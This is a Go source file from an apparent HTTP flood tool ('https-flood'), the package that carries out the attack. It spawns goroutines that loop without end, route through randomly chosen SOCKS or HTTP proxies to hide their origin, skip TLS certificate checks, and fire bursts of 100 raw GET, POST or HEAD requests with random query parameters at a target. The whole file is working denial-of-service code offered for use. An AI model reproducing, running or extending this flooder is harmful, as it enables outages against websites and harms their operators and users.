// Package attack implements the three flood modes: CC (GET), POST, and HEAD.
// Each worker picks a random proxy, opens a TCP connection through it, and
// sends a burst of 100 raw HTTP/1.1 requests over that single connection.
package attack

import (
	"crypto/tls"
	"fmt"
	"math/rand"
	"net"
	"strings"
	"sync"
	"time"

	"github.com/abubakar508/https-flood/internal/proxy"
	"github.com/abubakar508/https-flood/internal/utils"
)

// ---------------------------------------------------------------------------
// Attack configuration
// ---------------------------------------------------------------------------

// Config holds all parameters for an attack run.
type Config struct {
	Target   string
	Path     string
	Port     int
	Protocol string // "http" or "https"
	Cookies  string
	PostData string
	ProxyTyp int // proxy.TypeSOCKS5 / TypeSOCKS4 / TypeHTTP
	Brute    bool // TCP_NODELAY aggressive mode
	Mode     string // "cc", "post", "head"
}

// ---------------------------------------------------------------------------
// Public API
// ---------------------------------------------------------------------------

// Start spawns n goroutines that flood the target until stop is closed.
func Start(cfg Config, proxies *proxy.List, n int, stop <-chan struct{}) {
	var wg sync.WaitGroup
	for i := 0; i < n; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			worker(cfg, proxies, stop)
		}()
	}
	<-stop
	wg.Wait()
}

// ---------------------------------------------------------------------------
// Worker – infinite loop picking proxies and sending bursts
// ---------------------------------------------------------------------------

func worker(cfg Config, proxies *proxy.List, stop <-chan struct{}) {
	for {
		select {
		case <-stop:
			return
		default:
		}

		proxyAddr := proxies.Random()
		if proxyAddr == "" {
			time.Sleep(500 * time.Millisecond)
			continue
		}

		conn, err := dialTarget(cfg, proxyAddr)
		if err != nil {
			time.Sleep(100 * time.Millisecond)
			continue
		}
		if cfg.Brute {
			if tcp, ok := conn.(*net.TCPConn); ok {
				tcp.SetNoDelay(true)
			}
		}

		// Burst 100 requests over this connection, then rotate
		burst(cfg, conn)
		conn.Close()
	}
}

// ---------------------------------------------------------------------------
// Dial through proxy + optional TLS
// ---------------------------------------------------------------------------

func dialTarget(cfg Config, proxyAddr string) (net.Conn, error) {
	conn, err := proxy.Dial(proxyAddr, cfg.ProxyTyp, cfg.Target, cfg.Port)
	if err != nil {
		return nil, err
	}
	if cfg.Protocol == "https" {
		tlsConn := tls.Client(conn, &tls.Config{
			InsecureSkipVerify: true,
			ServerName:         cfg.Target,
		})
		if err := tlsConn.Handshake(); err != nil {
			conn.Close()
			return nil, err
		}
		return tlsConn, nil
	}
	return conn, nil
}

// ---------------------------------------------------------------------------
// Burst – send 100 requests over one connection
// ---------------------------------------------------------------------------

func burst(cfg Config, conn net.Conn) {
	add := "?"
	if strings.Contains(cfg.Path, "?") {
		add = "&"
	}

	for i := 0; i < 100; i++ {
		select {
		default:
		}

		request := buildRequest(cfg.Mode, cfg, add)
		if _, err := fmt.Fprint(conn, request); err != nil {
			return
		}
	}
}

// ---------------------------------------------------------------------------
// Build a raw HTTP/1.1 request string
// ---------------------------------------------------------------------------

func buildRequest(mode string, cfg Config, add string) string {
	var methodUpper string
	switch mode {
	case "cc":
		methodUpper = "GET"
	case "head":
		methodUpper = "HEAD"
	case "post":
		methodUpper = "POST"
	default:
		methodUpper = "GET"
	}

	header := utils.GenRequestHeader(mode, cfg.Target, cfg.Path, cfg.Cookies, cfg.PostData)
	path := cfg.Path

	if mode == "cc" || mode == "head" {
		path = path + add + "r=" + utils.RandomParam()
		hostLine := fmt.Sprintf("%s %s HTTP/1.1\r\nHost: %s\r\n", methodUpper, path, cfg.Target)
		return hostLine + header
	}
	// post mode – header already includes the POST line
	return header
}

var _ = rand.New(rand.NewSource(time.Now().UnixNano()))
